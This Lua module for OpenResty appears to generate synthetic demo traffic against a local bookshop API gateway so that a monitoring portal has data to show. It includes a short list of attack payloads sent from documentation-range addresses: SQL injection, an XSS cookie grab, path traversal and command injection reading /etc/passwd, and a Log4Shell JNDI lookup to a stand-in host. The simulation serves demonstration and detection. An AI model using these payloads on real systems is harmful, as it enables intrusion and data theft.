--- The clients of the sample API. All of them are invented: the ones who attack have
-- addresses kept for documentation, that belong to nobody.
local cjson = require "cjson.safe"
local http = require "resty.http"

local _M = {}

local GATEWAY = "http://127.0.0.1:8000"
local SECONDS_BETWEEN_REQUESTS = 0.25
-- Sent quickly at the start, so that the first visitor finds a portal with data.
local FIRST_REQUESTS = 400
local FIRST_CLIENTS = 8

-- First address of large networks, for their country: nobody has it.
local COUNTRIES = {
  "90.0.0.0", "90.0.0.0", "90.0.0.0", "82.64.0.0", "53.0.0.0", "53.0.0.0", "73.0.0.0", "73.0.0.0", "12.0.0.0", "25.0.0.0",
  "133.0.0.0", "151.3.0.0", "80.24.0.0", "177.0.0.0", "1.128.0.0", "41.0.0.0", "49.32.0.0", "24.48.0.0",
}
local ATTACKERS = { "192.0.2.14", "198.51.100.7", "198.51.100.23", "203.0.113.66", "203.0.113.99" }
local ATTACKS = {
  "1' OR '1'='1' -- ", "1 UNION SELECT login, password FROM users", "<script>alert(document.cookie)</script>",
  "../../../../etc/passwd", "; cat /etc/passwd", "${jndi:ldap://attack.example/a}",
}
local SEARCHES = { "verne", "austen", "the", "dracula", "hugo", "time" }

local function pick(list)
  return list[math.random(#list)]
end

--- The keys of these clients open nothing but the sample API.
local function key_of(consumer)
  return "demo-" .. consumer
end

local function browse(consumer)
  local path = math.random() < 0.5 and "/books/" .. math.random(8) or "/books?search=" .. pick(SEARCHES)
  return { path = path, key = key_of(consumer), address = pick(COUNTRIES) }
end

local function order(consumer)
  local body = cjson.encode({ book = math.random(8), quantity = math.random(3) })
  return { method = "POST", path = "/orders", body = body, key = key_of(consumer), address = pick(COUNTRIES) }
end

local function ask(consumer)
  local body = cjson.encode({ model = "demo-model", messages = { { role = "user", content = "What should I read?" } } })
  return { method = "POST", path = "/models/v1/chat/completions", body = body, key = key_of(consumer), address = pick(COUNTRIES) }
end

--- What a client does, with its part of the traffic in percents.
local SCENARIOS = {
  { 30, function() return browse("web-shop") end },
  { 22, function() return browse("mobile-app") end },
  -- Too fast for its quota.
  { 14, function() return browse("price-comparator") end },
  { 12, function() return { path = "/reviews", address = pick(COUNTRIES) } end },
  { 7, function() return order("web-shop") end },
  { 3, function() return { path = "/books/404", key = key_of("mobile-app"), address = pick(COUNTRIES) } end },
  { 2, function() return { path = "/books", key = "stolen", address = pick(COUNTRIES) } end },
  { 1, function() return { path = "/newsletter", address = pick(COUNTRIES) } end },
  { 3, function() return { path = "/reviews?search=" .. ngx.escape_uri(pick(ATTACKS)), address = pick(ATTACKERS) } end },
  { 3, function() return ask("alice") end },
  { 2, function() return ask("bruno") end },
  { 1, function() return ask("chloe") end },
}

local function choose()
  local draw = math.random(100)
  for _, scenario in ipairs(SCENARIOS) do
    draw = draw - scenario[1]
    if draw <= 0 then
      return scenario[2]()
    end
  end
end

--- Sends one request. Its answer matters to the portal, not here.
local function send()
  local request = choose()
  local client = http.new()
  client:set_timeout(10000)
  client:request_uri(GATEWAY .. request.path, {
    method = request.method or "GET",
    body = request.body,
    headers = {
      ["Host"] = "bookshop.example", ["User-Agent"] = "demo", ["Accept"] = "application/json",
      ["Content-Type"] = request.body and "application/json", ["X-API-Key"] = request.key,
      ["X-Forwarded-For"] = request.address,
    },
  })
end

local function first_requests(premature)
  for _ = 1, premature and 0 or FIRST_REQUESTS / FIRST_CLIENTS do
    send()
  end
end

function _M.start()
  math.randomseed(ngx.time())
  for _ = 1, FIRST_CLIENTS do
    assert(ngx.timer.at(0, first_requests))
  end
  assert(ngx.timer.every(SECONDS_BETWEEN_REQUESTS, function(premature)
    if not premature then
      send()
    end
  end))
end

return _M
